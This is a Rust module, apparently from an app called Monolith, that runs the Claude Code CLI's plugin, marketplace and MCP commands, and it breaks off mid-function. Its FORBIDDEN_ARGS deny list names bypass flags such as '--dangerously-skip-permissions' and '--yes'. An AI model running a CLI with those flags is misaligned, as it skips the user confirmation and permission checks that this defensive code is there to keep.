//! The extension library through the CLI's own commands (W4-06; docs/design/extensions.md
//! "Library"; extensions research §3.2-§4.5; roadmap D5).
//!
//! - **One typed command per click** ([`ExtCommand`]): `plugin list --json [--available]`,
//!   `plugin marketplace list --json`, `plugin install|uninstall|enable|disable … --json`,
//!   `plugin configure <id> --json [--values-stdin]`, `plugin marketplace add|remove|update
//!   … --json`, `mcp list`, and (W4-07, [`crate::extmcp`]) `mcp add-json <name> -`, `mcp
//!   remove` and `mcp logout`. Arguments are built here only, checked against
//!   [`FORBIDDEN_ARGS`]: never `-y`, `--yes`, `--prune`, `--all`, `--config` or
//!   `--marketplace` (a marketplace-declared command is accepted only with
//!   `--accept-command <sha256>` after the user's second click on exactly what the CLI
//!   showed; hard constraint 4).
//! - **Only a command this app showed can be accepted** ([`Shown`]): the runtime remembers,
//!   per account and plugin, the one hash the CLI's latest run reported and the UI was given
//!   to show. An accept with any other hash is refused before anything runs
//!   (`commandNotShown`), a hash is used once, and a command too long to show in full is
//!   never remembered.
//! - **Results come from the last stdout line only** ([`result_line`]): the CLI prints a
//!   marketplace's declared command ahead of the result, so an earlier line that looks like
//!   JSON is ignored. Lists are whole-output JSON ([`json_value`]).
//! - **CLI output is hostile text** ([`clean`], [`visible`]): escape sequences and control
//!   and bidirectional characters are removed from messages and descriptions and every
//!   text is capped; a declared command is shown verbatim with each hidden character as a
//!   visible `⟨U+XXXX⟩` token. Plugin MCP server definitions keep their names only; marketplace
//!   URLs lose credentials, query and fragment; `installPath` and account identifiers are
//!   dropped unread.
//! - **Secrets go by stdin only** ([`ClaudeAdapter::ext_save_options`]): option values become
//!   the JSON object `configure --values-stdin` reads; they are never on a command line, in
//!   a log line or kept (the request's `Debug` shows a byte count). A CLI message that
//!   repeats a value has it replaced before it is returned ([`scrub`]).
//! - **Guards before anything runs** ([`check_change`]): every change on the adopted default
//!   login needs the user's extra confirmation ("This changes your own Claude Code setup
//!   outside Monolith", D5; `ownSetupConfirm`), and every change is refused under the
//!   organization's `extensionsReadOnly` (C8; `policyLocked`). Project and local scopes run
//!   in the project folder only while Monolith's trust for it matches (C10; `trustRequired`);
//!   everything else runs in the account's own empty `extensions` folder.
//! - **One CLI subcommand per account at a time**, under the profile's CLI lock, never
//!   killed early: a command that outlives its wait keeps the lock until it exits (short
//!   commands that ended mid token refresh signed users out, cl-2.1.300-330).
//!
//! Network: Monolith itself fetches nothing. Marketplace clones and plugin downloads are the
//! CLI's own traffic, after a click (C12). Whether `plugin list --available` and `marketplace
//! list` stay offline is V2's question ([`LISTS_OFFLINE_VERIFIED`]); until then the UI lists
//! on a click only.

use std::collections::BTreeMap;
use std::path::PathBuf;
use std::sync::Arc;
use std::time::Duration;

use monolith_core::extensions::is_plugin_id;
use monolith_core::library::{
    self, CatalogEntry, LibraryAction, LibraryMarketplace, LibraryOutcome, LibraryPlugin, LibraryPreview, LibraryScope,
    OptionsSaved, PluginOption, PluginOptions, ShownCommand,
};
use monolith_core::mcp_library::check_new_name;
use monolith_core::{PolicyEffect, PolicyView, Profile, Timestamp};
use serde_json::{Map, Value};

use crate::adapter::{AdapterError, ClaudeAdapter, normalize_cwd};
use crate::auth::AuthError;
use crate::mcp_login::check_server_name;
use crate::runner::{RunError, RunOutput, RunRequest, Stdin};
use crate::stream;

/// V2 (W3-09) shows whether `plugin list --json --available` and `plugin marketplace list
/// --json` make no network request. Until then they run on a click only, never when a view
/// opens or after a change (roadmap W4-06 "In"); the UI mirrors it (`lib/library/model.ts`).
pub const LISTS_OFFLINE_VERIFIED: bool = false;

/// How long a change may run before Monolith stops waiting (a clone or download can take
/// long). It is never killed: the account's CLI lock stays held until it exits.
pub const CHANGE_TIMEOUT: Duration = Duration::from_secs(300);

/// Arguments no library command ever carries (module docs).
pub const FORBIDDEN_ARGS: &[&str] = &[
    "-y",
    "--yes",
    "--prune",
    "-a",
    "--all",
    "--config",
    "--marketplace",
    "--claudeai",
    "--sparse",
    "--plugin-dir",
    "--plugin-url",
    "--no-browser",
    "--dangerously-skip-permissions",
];

/// The account's own folder the account-level commands run in (under its profile root).
pub const ACCOUNT_FOLDER: &str = "extensions";

/// Caps on what is kept of the CLI's output.
pub const MAX_MESSAGE: usize = 2_000;
pub const MAX_DESCRIPTION: usize = 500;
pub const MAX_COMMAND: usize = 8_000;
pub const MAX_LIST: usize = 1_000;
pub const MAX_MCP_LIST: usize = 64 << 10;
/// At most this many option values are sent at once, each one line of at most 4 KiB.
pub const MAX_OPTIONS: usize = 64;
pub const MAX_OPTION_VALUE: usize = 4 << 10;

/// One library subcommand.
#[derive(Clone, Debug, PartialEq, Eq)]
pub enum ExtCommand {
    /// `plugin list --json [--available]`.
    PluginList { available: bool },
    /// `plugin marketplace list --json`.
    MarketplaceList,
    /// A change the user clicked.
    Change(LibraryAction),
    /// `plugin configure <id> --json`.
    ShowOptions { id: String },
    /// `plugin configure <id> --values-stdin --json` (the values on stdin).
    SaveOptions { id: String },
    /// `mcp list` (text; health-checks, so stdio servers start: a click only).
    McpList,
    /// `mcp add-json <name> - --scope <s> [--client-secret]`: the configuration on stdin, the
    /// client secret in the child's environment (W4-07).
    McpAdd { name: String, scope: LibraryScope, client_secret: bool },
    /// `mcp remove <name> --scope <s>` (W4-07).
    McpRemove { name: String, scope: LibraryScope },
    /// `mcp logout <name>` (W4-07): it revokes tokens where the server supports it.
    McpLogout { name: String },
}

fn invalid(what: &str) -> AdapterError {
    AdapterError::Invalid(what.to_string())
}

fn check_plugin_id(id: &str) -> Result<(), AdapterError> {
    if is_plugin_id(id) && !id.starts_with('-') { Ok(()) } else { Err(invalid("not a plugin id (name@marketplace)")) }
}

impl ExtCommand {
    /// The arguments, exactly as passed (no shell). Refuses an id, name, source or hash
    /// that is not of the expected kind.
    pub fn args(&self) -> Result<Vec<String>, AdapterError> {
        let s = |v: &[&str]| v.iter().map(|a| (*a).to_string()).collect::<Vec<String>>();
        let args = match self {
            ExtCommand::PluginList { available: false } => s(&["plugin", "list", "--json"]),
            ExtCommand::PluginList { available: true } => s(&["plugin", "list", "--json", "--available"]),
            ExtCommand::MarketplaceList => s(&["plugin", "marketplace", "list", "--json"]),
            ExtCommand::McpList => s(&["mcp", "list"]),
            ExtCommand::McpAdd { name, scope, client_secret } => {
                check_new_name(name).map_err(|e| AdapterError::Library { code: e.code, message: e.message })?;
                let mut a = s(&["mcp", "add-json", name, "-", "--scope", scope.as_str()]);
                if *client_secret {
                    a.push("--client-secret".into());
                }
                a
            }
            ExtCommand::McpRemove { name, scope } => {
                check_server_name(name)?;
                s(&["mcp", "remove", name, "--scope", scope.as_str()])
            }
            ExtCommand::McpLogout { name } => {
                check_server_name(name)?;
                s(&["mcp", "logout", name])
            }
            ExtCommand::ShowOptions { id } => {
                check_plugin_id(id)?;
                s(&["plugin", "configure", id, "--json"])
            }
            ExtCommand::SaveOptions { id } => {
                check_plugin_id(id)?;
                s(&["plugin", "configure", id, "--values-stdin", "--json"])
            }
            ExtCommand::Change(action) => match action {
                LibraryAction::Install { id, scope, accept_sha256 } => {
                    check_plugin_id(id)?;
                    if id.ends_with("@skills-dir") || id.ends_with("@synced") || id.ends_with("@builtin") {
                        return Err(invalid("only a marketplace plugin is installed"));
                    }
                    let mut a = s(&["plugin", "install", id, "--scope", scope.as_str(), "--json"]);
                    if let Some(sha) = accept_sha256 {
                        if !library::is_sha256(sha) {
                            return Err(invalid("not a sha256 the CLI reported"));
                        }
                        a.extend(["--accept-command".to_string(), sha.clone()]);
                    }
                    a
                }
                LibraryAction::Uninstall { id, scope, keep_data } => {
                    check_plugin_id(id)?;
                    let mut a = s(&["plugin", "uninstall", id, "--scope", scope.as_str(), "--json"]);
                    if *keep_data {
                        a.push("--keep-data".into());
                    }
                    a
                }
                LibraryAction::Enable { id, scope } => {
                    check_plugin_id(id)?;
                    s(&["plugin", "enable", id, "--scope", scope.as_str(), "--json"])
                }
                LibraryAction::Disable { id, scope } => {
                    check_plugin_id(id)?;
                    s(&["plugin", "disable", id, "--scope", scope.as_str(), "--json"])
                }
                LibraryAction::MarketplaceAdd { source } => {
                    if !library::is_marketplace_source(source) {
                        return Err(invalid("not a marketplace source (owner/repo, a URL or a folder)"));
                    }
                    s(&["plugin", "marketplace", "add", source, "--scope", "user", "--json"])
                }
                LibraryAction::MarketplaceRemove { name } => {
                    if !library::is_marketplace_name(name) {
                        return Err(invalid("not a marketplace name"));
                    }
                    s(&["plugin", "marketplace", "remove", name, "--json"])
                }
                LibraryAction::MarketplaceUpdate { name } => {
                    if !library::is_marketplace_name(name) {
                        return Err(invalid("not a marketplace name"));
                    }
                    s(&["plugin", "marketplace", "update", name, "--json"])
                }
            },
        };
        check_args(&args)?;
        Ok(args)
    }

    /// The command changes the account's (or the project's) setup.
    pub fn is_change(&self) -> bool {
        matches!(
            self,
            ExtCommand::Change(_)
                | ExtCommand::SaveOptions { .. }
                | ExtCommand::McpAdd { .. }
                | ExtCommand::McpRemove { .. }
                | ExtCommand::McpLogout { .. }
        )
    }

    /// The kind (logs: never an id, a source or a value).
    pub fn kind(&self) -> &'static str {
        match self {
            ExtCommand::PluginList { available: false } => "pluginList",
            ExtCommand::PluginList { available: true } => "pluginListAvailable",
            ExtCommand::MarketplaceList => "marketplaceList",
            ExtCommand::Change(a) => a.kind(),
            ExtCommand::ShowOptions { .. } => "showOptions",
            ExtCommand::SaveOptions { .. } => "saveOptions",
            ExtCommand::McpList => "mcpList",
            ExtCommand::McpAdd { .. } => "mcpAdd",
            ExtCommand::McpRemove { .. } => "mcpRemove",
            ExtCommand::McpLogout { .. } => "mcpLogout",
        }
    }
}

/// Refuses an argument list that carries any of [`FORBIDDEN_ARGS`] (also as `--x=v`).
pub fn check_args(args: &[String]) -> Result<(), AdapterError> {
    for a in args {
        let flag = a.split_once('=').map_or(a.as_str(), |(f, _)| f);
        if FORBIDDEN_ARGS.contains(&flag) {
            return Err(AdapterError::Invalid(format!("{flag} is never passed")));
        }
    }
    Ok(())
}

/// The adopted default login (the user's own `~/.claude`, also used by their terminal and
/// IDE): a change there reaches their setup outside Monolith (D5).
pub fn is_own_setup(profile: &Profile) -> bool {
    profile.id.is_default() || profile.home_dir.is_none()
}

/// The guards of a change, before anything runs (module docs): `ownSetupConfirm` and
/// `policyLocked`.
pub fn check_change(profile: &Profile, own_setup_confirmed: bool, policy: &PolicyView) -> Result<(), AdapterError> {
    if policy.has(PolicyEffect::ExtensionsReadOnly) {
        return Err(AdapterError::Library {
            code: "policyLocked",
            message: "your organization manages this account's plugins; they are read-only here".into(),
        });
    }
    if is_own_setup(profile) && !own_setup_confirmed {
        return Err(AdapterError::Library {
            code: "ownSetupConfirm",
            message: "this changes your own Claude Code setup outside Monolith; confirm it first".into(),
        });
    }
    Ok(())
}

// ---------------------------------------------------------------------------------------
// Hostile text
// ---------------------------------------------------------------------------------------

/// Removes escape sequences (CSI, OSC and two-character ones).
fn strip_escapes(s: &str) -> String {
    let mut out = String::with_capacity(s.len());
    let mut it = s.chars().peekable();
    while let Some(c) = it.next() {
        if c != '\u{1b}' {
            out.push(c);
            continue;
        }
        match it.next() {
            Some('[') => {
                // Parameters and intermediates, then one final byte in @..~.
                for d in it.by_ref() {
                    if ('@'..='~').contains(&d) {
                        break;
                    }
                }
            }
            Some(']') => {
                // Until BEL or ST (ESC \).
                while let Some(d) = it.next() {
                    if d == '\u{7}' {
                        break;
                    }
                    if d == '\u{1b}' {
                        let _ = it.next_if_eq(&'\\');
                        break;
                    }
                }
            }
            _ => {}
        }
    }
    out
}

/// CLI text for display: escape sequences, control and bidirectional characters removed,
/// hidden characters dropped, blanks collapsed at the ends, capped at `max` bytes.
pub fn clean(s: &str, max: usize) -> String {
    let text = stream::clean_text(&strip_escapes(s));
    let text: String = text.chars().filter(|c| !stream::hidden(*c) || matches!(c, '\n' | '\t')).collect();
    let (cut, more) = stream::truncate(text.trim(), max);
    if more { format!("{cut}…") } else { cut.to_string() }
}

/// One line of CLI text ([`clean`], newlines and tabs as spaces).
pub fn clean_line(s: &str, max: usize) -> String {
    clean(&s.replace(['\n', '\r', '\t'], " "), max)
}

/// A declared command verbatim, with each hidden or control character (newlines too) as
/// a visible `⟨U+XXXX⟩` token: the text, whether it had any, and whether it was cut.
pub fn visible(s: &str, max: usize) -> (String, bool, bool) {
    let mut found = false;
    let mut out = String::new();
    for c in s.chars() {
        if stream::hidden(c) || c.is_control() {
            found = true;
            out.push_str(&format!("⟨U+{:04X}⟩", u32::from(c)));
        } else {
            out.push(c);
        }
    }
    let (cut, more) = stream::truncate(&out, max);
    (if more { format!("{cut}…") } else { cut.to_string() }, found, more)
}

/// `text` without any of the values the user just typed (a CLI error may repeat one).
pub fn scrub<'a>(text: &str, values: impl Iterator<Item = &'a String>) -> String {
    // Longest first, so a value that contains another is replaced whole.
    let mut values: Vec<&String> = values.filter(|v| !v.trim().is_empty()).collect();
    values.sort_by_key(|v| std::cmp::Reverse(v.len()));
    values.into_iter().fold(text.to_string(), |t, v| t.replace(v.as_str(), "•••"))
}

/// A URL as shown: scheme, host and path, without credentials, query or fragment.
pub fn safe_url(url: &str) -> String {
    let url = url.split(['?', '#']).next().unwrap_or("");
    let (scheme, rest) = url.split_once("://").unwrap_or(("", url));
    let (authority, path) = rest.split_once('/').map_or((rest, ""), |(a, p)| (a, p));
    let host = authority.rsplit_once('@').map_or(authority, |(_, h)| h);
    let shown = if scheme.is_empty() { format!("{host}/{path}") } else { format!("{scheme}://{host}/{path}") };
    clean_line(shown.trim_end_matches('/'), 300)
}

// ---------------------------------------------------------------------------------------
// Output
// ---------------------------------------------------------------------------------------

/// The `--json` result: the object on the last non-empty stdout line, and nothing else.
pub fn result_line(stdout: &str) -> Option<Map<String, Value>> {
    let last = stdout.lines().rev().find(|l| !l.trim().is_empty())?;
    match serde_json::from_str::<Value>(last.trim()) {
        Ok(Value::Object(m)) => Some(m),
        _ => None,
    }
}

/// A whole-output JSON value (lists): the output, else from the first line that opens
/// one (a CLI may print a notice before it).
pub fn json_value(stdout: &str, open: char) -> Option<Value> {
    if let Ok(v) = serde_json::from_str::<Value>(stdout.trim()) {
        return Some(v);
    }
    let mut at = 0usize;
    for line in stdout.split_inclusive('\n') {
        if line.trim_start().starts_with(open)
            && let Some(rest) = stdout.get(at..)
            && let Ok(v) = serde_json::from_str::<Value>(rest.trim())
        {
            return Some(v);
        }
        at += line.len();
    }
    None
}

fn text(m: &Map<String, Value>, key: &str, max: usize) -> Option<String> {
    let s = clean_line(m.get(key)?.as_str()?, max);
    (!s.is_empty()).then_some(s)
}

fn flag(m: &Map<String, Value>, key: &str) -> bool {
    m.get(key).and_then(Value::as_bool).unwrap_or(false)
}

fn count(m: &Map<String, Value>, key: &str) -> Option<u32> {
    m.get(key).and_then(Value::as_u64).map(|n| u32::try_from(n).unwrap_or(u32::MAX))
}

fn shown_command(v: &Value) -> Option<ShownCommand> {
    let m = v.as_object()?;
    let sha = m.get("sha256").and_then(Value::as_str).filter(|s| library::is_sha256(s))?.to_string();
    let raw = m.get("command").and_then(Value::as_str)?;
    let (command, hidden_characters, truncated) = visible(raw, MAX_COMMAND);
    Some(ShownCommand {
        command,
        sha256: sha,
        plugin_id: m.get("pluginId").and_then(Value::as_str).filter(|s| is_plugin_id(s)).map(str::to_string),
        marketplace: m
            .get("marketplace")
            .and_then(Value::as_str)
            .filter(|s| library::is_marketplace_name(s))
            .map(str::to_string),
        kind: text(m, "kind", 32),
        matched: m.get("acceptCommandMatched").and_then(Value::as_bool),
        hidden_characters,
        truncated,
    })
}

/// The outcome of a change from its output (module docs): the last line's object; without
/// one, the exit code and the end of stderr (cleaned).
pub fn outcome(action: &LibraryAction, out: &RunOutput, at: Timestamp) -> LibraryOutcome {
    let line = result_line(&out.stdout);
    let m = line.as_ref();
    let get = |key: &str, max: usize| m.and_then(|m| text(m, key, max));
    let already = m.is_some_and(|m| flag(m, "alreadyInGoalState"))
        || get("failureCode", 64).as_deref() == Some("already_in_goal_state");
    let failed = get("outcome", 16).as_deref() == Some("failed");
    let message = get("message", MAX_MESSAGE).unwrap_or_else(|| {
        let tail: String =
            out.stderr.lines().rev().take(5).collect::<Vec<_>>().into_iter().rev().collect::<Vec<_>>().join("\n");
        clean(&tail, MAX_MESSAGE)
    });
    LibraryOutcome {
        ok: (out.exit_code == Some(0) && !failed && m.is_some()) || already,
        action: action.kind().to_string(),
        outcome: get("outcome", 16),
        message,
        failure_code: get("failureCode", 64),
        plugin_id: m
            .and_then(|m| m.get("pluginId"))
            .and_then(Value::as_str)
            .filter(|s| is_plugin_id(s))
            .map(str::to_string),
        scope: get("scope", 16),
        marketplace: m
            .and_then(|m| m.get("marketplace"))
            .and_then(Value::as_str)
            .filter(|s| library::is_marketplace_name(s))
            .map(str::to_string),
        shown_command: m.and_then(|m| m.get("shownCommand")).and_then(shown_command),
        unset_option_count: m.and_then(|m| count(m, "unsetOptionCount")),
        already_in_goal_state: already,
        kept_data: m.and_then(|m| m.get("keptData")).and_then(Value::as_bool),
        saved_kept: get("savedKept", 64),
        command_failed: m.is_some_and(|m| flag(m, "commandFailed")),
        // shape: `uninstalled` is not in the documented result (fake-claude reports it).
        uninstalled: m
            .and_then(|m| m.get("uninstalled"))
            .and_then(Value::as_array)
            .map(|a| {
                a.iter().filter_map(Value::as_str).filter(|s| is_plugin_id(s)).take(200).map(str::to_string).collect()
            })
            .unwrap_or_default(),
        exit_code: out.exit_code,
        at,
    }
}

fn plugin_row(v: &Value) -> Option<LibraryPlugin> {
    let m = v.as_object()?;
    let id = m.get("id").and_then(Value::as_str).filter(|id| is_plugin_id(id))?.to_string();
    let (name, origin) = id.split_once('@').map(|(n, o)| (n.to_string(), o.to_string()))?;
    let errors = m.get("errors").and_then(Value::as_array);
    Some(LibraryPlugin {
        name,
        origin,
        scope: text(m, "scope", 16),
        version: text(m, "version", 32),
        enabled: flag(m, "enabled"),
        errors: errors
            .map(|e| e.iter().filter_map(Value::as_str).take(3).map(|s| clean_line(s, 300)).collect())
            .unwrap_or_default(),
        error_count: errors.map_or(0, |e| u32::try_from(e.len()).unwrap_or(u32::MAX)),
        note_count: m.get("notes").and_then(Value::as_array).map_or(0, |n| u32::try_from(n.len()).unwrap_or(u32::MAX)),
        has_user_config: flag(m, "hasUserConfig"),
        project_enabled: m.get("projectEnabled").and_then(Value::as_bool),
        installed_at: text(m, "installedAt", 40),
        last_updated: text(m, "lastUpdated", 40),
        // Names only: the definitions can hold env and header values (C2).
        mcp_servers: m
            .get("mcpServers")
            .and_then(Value::as_object)
            .map(|s| s.keys().take(50).map(|k| clean_line(k, 100)).collect())
            .unwrap_or_default(),
        id,
    })
}

/// The installed rows of `plugin list --json` (an array) or of `--available` (the
/// object's `installed`), deduplicated by id and scope, at most [`MAX_LIST`].
pub fn parse_installed(v: &Value) -> Vec<LibraryPlugin> {
    let rows = match v {
        Value::Array(a) => a.as_slice(),
        Value::Object(o) => o.get("installed").and_then(Value::as_array).map_or(&[][..], Vec::as_slice),
        _ => &[],
    };
    let mut out: Vec<LibraryPlugin> = Vec::new();
    for row in rows.iter().take(MAX_LIST) {
        if let Some(p) = plugin_row(row)
            && !out.iter().any(|o| o.id == p.id && o.scope == p.scope)
        {
            out.push(p);
        }
    }
    out
}

fn source_kind(v: Option<&Value>) -> String {
    match v {
        Some(Value::String(_)) => "path".into(),
        Some(Value::Object(o)) => match o.get("source").and_then(Value::as_str) {
            Some(k @ ("github" | "git" | "url" | "npm" | "command" | "pip")) => k.into(),
            _ => "other".into(),
        },
        _ => "other".into(),
    }
}

/// The `available` rows of `plugin list --json --available`.
pub fn parse_available(v: &Value) -> Vec<CatalogEntry> {
    let rows = v.get("available").and_then(Value::as_array).map_or(&[][..], Vec::as_slice);
    let mut out: Vec<CatalogEntry> = Vec::new();
    for row in rows.iter().take(MAX_LIST) {
        let Some(m) = row.as_object() else { continue };
        let Some(id) = m.get("pluginId").and_then(Value::as_str).filter(|id| is_plugin_id(id)) else { continue };
        let Some((name, market)) = id.split_once('@') else { continue };
        if out.iter().any(|e| e.plugin_id == id) {
            continue;
        }
        out.push(CatalogEntry {
            plugin_id: id.to_string(),
            name: name.to_string(),
            marketplace: market.to_string(),
            description: text(m, "description", MAX_DESCRIPTION),
            version: text(m, "version", 32),
            install_count: m.get("installCount").and_then(Value::as_u64),
            source_kind: source_kind(m.get("source")),
            // shape: no documented field; a marketplace may mark an entry deprecated.
            deprecated: flag(m, "deprecated"),
        });
    }
    out
}

/// `plugin marketplace list --json`: one row per marketplace; `auto_update` from the
/// settings files' `extraKnownMarketplaces` (`settings`: name → flag), else the default.
pub fn parse_marketplaces(v: &Value, settings: &BTreeMap<String, bool>) -> Vec<LibraryMarketplace> {
    let rows = v.as_array().map_or(&[][..], Vec::as_slice);
    let mut out: Vec<LibraryMarketplace> = Vec::new();
    for row in rows.iter().take(200) {
        let Some(m) = row.as_object() else { continue };
        let Some(name) = m.get("name").and_then(Value::as_str).filter(|n| library::is_marketplace_name(n)) else {
            continue;
        };
        if out.iter().any(|o| o.name == name) {
            continue;
        }
        let source = match m.get("source").and_then(Value::as_str) {
            Some(s @ ("github" | "git" | "url" | "directory" | "file" | "claudeai")) => s.to_string(),
            _ => "other".to_string(),
        };
        let location = match source.as_str() {
            "github" => text(m, "repo", 200),
            "git" | "url" => m.get("url").and_then(Value::as_str).map(safe_url),
            "directory" | "file" => text(m, "path", 400),
            _ => None,
        };
        let tier = library::tier(name, &source, location.as_deref());
        let (auto_update, from) = match settings.get(name) {
            Some(on) => (*on, "settings"),
            None => (library::auto_update_default(name, tier), "default"),
        };
        out.push(LibraryMarketplace {
            name: name.to_string(),
            source,
            location,
            git_ref: text(m, "ref", 100),
            tier,
            auto_update,
            auto_update_from: from.to_string(),
        });
    }
    out
}

/// `plugin configure <id> --json`: the options, sensitive values never kept (the CLI
/// never prints them; a value it printed for one anyway is dropped).
pub fn parse_options(id: &str, stdout: &str) -> Result<PluginOptions, AdapterError> {
    let v = result_line(stdout)
        .map(Value::Object)
        .or_else(|| json_value(stdout, '{'))
        .ok_or_else(|| AdapterError::Io("the plugin's options are not a JSON object".into()))?;
    let schema = v.get("schema").and_then(Value::as_object).cloned().unwrap_or_default();
    let inputs = v.get("inputs").and_then(Value::as_object).cloned().unwrap_or_default();
    let choices = v.get("choices").and_then(Value::as_object).cloned().unwrap_or_default();
    let configured: Vec<&str> = v
        .get("configured")
        .and_then(Value::as_array)
        .map(|a| a.iter().filter_map(Value::as_str).collect())
        .unwrap_or_default();
    let mut options = Vec::new();
    for (key, spec) in schema.iter().take(MAX_OPTIONS) {
        if key.is_empty() || key.len() > 128 || key.chars().any(|c| c.is_control()) {
            continue;
        }
        let spec = spec.as_object().cloned().unwrap_or_default();
        let sensitive = flag(&spec, "sensitive");
        let kind = match spec.get("type").and_then(Value::as_str) {
            Some(k @ ("string" | "number" | "boolean" | "directory" | "file")) => k.to_string(),
            _ => "other".to_string(),
        };
        let value = if sensitive {
            None
        } else {
            inputs.get(key).or_else(|| spec.get("default")).and_then(|v| match v {
                Value::String(s) => Some(clean_line(s, MAX_OPTION_VALUE)),
                Value::Number(n) => Some(n.to_string()),
                Value::Bool(b) => Some(b.to_string()),
                _ => None,
            })
        };
        options.push(PluginOption {
            key: clean_line(key, 128),
            title: text(&spec, "title", 200),
            description: text(&spec, "description", MAX_DESCRIPTION),
            kind,
            sensitive,
            required: flag(&spec, "required"),
            configured: configured.contains(&key.as_str()),
            value,
            choices: choices
                .get(key)
                .and_then(Value::as_array)
                .map(|a| a.iter().filter_map(Value::as_str).take(100).map(|c| clean_line(c, 200)).collect())
                .unwrap_or_default(),
        });
    }
    Ok(PluginOptions { plugin_id: id.to_string(), options })
}

/// The stdin of `configure --values-stdin`: a JSON object of single-line strings. Refuses
/// a key the options do not list, a value with a line break, an empty map or too many.
pub fn options_stdin(known: &[String], values: &BTreeMap<String, String>) -> Result<Stdin, AdapterError> {
    if values.is_empty() || values.len() > MAX_OPTIONS {
        return Err(invalid("no options to save, or too many"));
    }
    let mut map = Map::new();
    for (k, v) in values {
        if !known.iter().any(|o| o == k) {
            return Err(invalid("an option the plugin does not declare"));
        }
        if v.len() > MAX_OPTION_VALUE || v.contains(['\n', '\r']) {
            return Err(invalid("an option value must be one line"));
        }
        map.insert(k.clone(), Value::String(v.clone()));
    }
    Ok(Stdin::new(Value::Object(map).to_string().into_bytes()))
}

/// What `configure --values-stdin --json` said, without any of the `values` just sent.
pub fn parse_saved(out: &RunOutput, values: &BTreeMap<String, String>) -> OptionsSaved {
    let line = result_line(&out.stdout);
    let names = |key: &str| -> Vec<String> {
        line.as_ref()
            .and_then(|m| m.get(key))
            .and_then(Value::as_array)
            .map(|a| a.iter().filter_map(Value::as_str).take(MAX_OPTIONS).map(|s| clean_line(s, 128)).collect())
            .unwrap_or_default()
    };
    let refused = line.as_ref().and_then(|m| m.get("refused")).and_then(Value::as_object);
    let message = refused
        .and_then(|r| text(r, "message", MAX_MESSAGE))
        .or_else(|| line.as_ref().and_then(|m| text(m, "message", MAX_MESSAGE)))
        .unwrap_or_else(|| clean(out.stderr.lines().last().unwrap_or(""), MAX_MESSAGE));
    let message = scrub(&message, values.values());
    OptionsSaved {
        // A run without a result line did not say it saved anything.
        ok: out.exit_code == Some(0) && refused.is_none() && line.is_some(),
        saved: names("saved"),
        unconfigured: names("unconfigured"),
        refused_option: refused.and_then(|r| text(r, "option", 128)),
        message,
    }
}

/// The files a change writes (the preview's list).
pub fn writes(action: &LibraryAction) -> Vec<String> {
    let scope_file = |s: LibraryScope| match s {
        LibraryScope::User => "userSettings",
        LibraryScope::Project => "projectSettings",
        LibraryScope::Local => "localSettings",
    };
    let v: Vec<&str> = match action {
        LibraryAction::Install { scope, .. } => vec![scope_file(*scope), "pluginCache"],
        LibraryAction::Uninstall { scope, .. } => vec![scope_file(*scope), "pluginCache", "credentials"],
        LibraryAction::Enable { scope, .. } | LibraryAction::Disable { scope, .. } => vec![scope_file(*scope)],
        LibraryAction::MarketplaceAdd { .. } => vec!["userSettings", "pluginCache"],
        LibraryAction::MarketplaceRemove { .. } => vec!["userSettings", "pluginCache", "credentials"],
        LibraryAction::MarketplaceUpdate { .. } => vec!["pluginCache"],
    };
    v.into_iter().map(str::to_string).collect()
}

// ---------------------------------------------------------------------------------------
// Running
// ---------------------------------------------------------------------------------------

/// The key of [`Shown`]: an account and a plugin id.
type ShownKey = (monolith_core::ProfileId, String);

/// The declared commands the UI was given to show: per account and plugin, the hash of the
/// CLI's latest report (module docs). In memory only.
#[derive(Debug, Default)]
pub struct Shown(std::sync::Mutex<std::collections::HashMap<ShownKey, String>>);

impl Shown {
    fn map(&self) -> std::sync::MutexGuard<'_, std::collections::HashMap<ShownKey, String>> {
        self.0.lock().unwrap_or_else(std::sync::PoisonError::into_inner)
    }

    /// Takes the hash shown for `plugin`, when it is `sha` (a hash is used once).
    fn take(&self, profile: &monolith_core::ProfileId, plugin: &str, sha: &str) -> bool {
        let key = (profile.clone(), plugin.to_string());
        let mut map = self.map();
        if map.get(&key).is_some_and(|s| s == sha) {
            map.remove(&key);
            return true;
        }
        false
    }

    /// Records what a run of `plugin` showed (nothing shown, or not all of it: forgotten).
    fn record(&self, profile: &monolith_core::ProfileId, plugin: &str, shown: Option<&ShownCommand>) {
        let key = (profile.clone(), plugin.to_string());
        let mut map = self.map();
        match shown {
            // The CLI must be talking about this plugin, and the user must see all of it.
            Some(s) if !s.truncated && s.plugin_id.as_deref() == Some(plugin) => {
                map.insert(key, s.sha256.clone());
            }
            _ => {
                map.remove(&key);
            }
        }
    }
}

/// Where a library command runs.
#[derive(Clone, Debug, PartialEq, Eq)]
pub enum ExtFolder {
    /// The account's own empty folder ([`ACCOUNT_FOLDER`]).
    Account,
    /// The project folder, with the fingerprint Monolith's trust recorded for it (`None`:
    /// not trusted, refused).
    Project { folder: PathBuf, trusted_fingerprint: Option<String> },
}

impl ClaudeAdapter {
    /// The folder a command runs in (blocking): the account's own folder (created), or the
    /// project folder once its trust matches what it runs now (`trustRequired`).
    pub fn ext_cwd(&self, profile: &Profile, folder: &ExtFolder) -> Result<PathBuf, AdapterError> {
        match folder {
            ExtFolder::Account => {
                let dir = self.config.paths.profile_root(&profile.id).join(ACCOUNT_FOLDER);
                std::fs::create_dir_all(&dir).map_err(|e| AdapterError::Io(e.to_string()))?;
                normalize_cwd(&dir)
            }
            ExtFolder::Project { folder, trusted_fingerprint } => {
                let cwd = normalize_cwd(folder)?;
                let report = crate::trust::inspect(&cwd);
                if let Some(item) = report.blocking() {
                    return Err(AdapterError::ProjectCredentialHelper(format!("{} in {}", item.name, item.source)));
                }
                if trusted_fingerprint.as_deref() != Some(report.fingerprint.as_str()) {
                    return Err(AdapterError::TrustRequired);
                }
                Ok(cwd)
            }
        }
    }

    /// Runs one library command (async; the lock and the run off the runtime's threads):
    /// the profile's environment, the profile's CLI lock, never killed early. The output is
    /// returned raw for the parsers; it is never logged.
    pub async fn ext_run(
        self: &Arc<Self>,
        profile: &Profile,
        folder: &ExtFolder,
        command: &ExtCommand,
        stdin: Option<Stdin>,
    ) -> Result<RunOutput, AdapterError> {
        self.ext_run_env(profile, folder, command, stdin, &[]).await
    }

    /// [`Self::ext_run`] with variables only this one child gets (an MCP client secret,
    /// W4-07). Their values are never logged (`RunRequest` shows names only).
    pub(crate) async fn ext_run_env(
        self: &Arc<Self>,
        profile: &Profile,
        folder: &ExtFolder,
        command: &ExtCommand,
        stdin: Option<Stdin>,
        extra_env: &[(&str, &str)],
    ) -> Result<RunOutput, AdapterError> {
        let args = command.args()?;
        let cli = self.resolve_cli().await?;
        let cwd = {
            let (me, p, f) = (Arc::clone(self), profile.clone(), folder.clone());
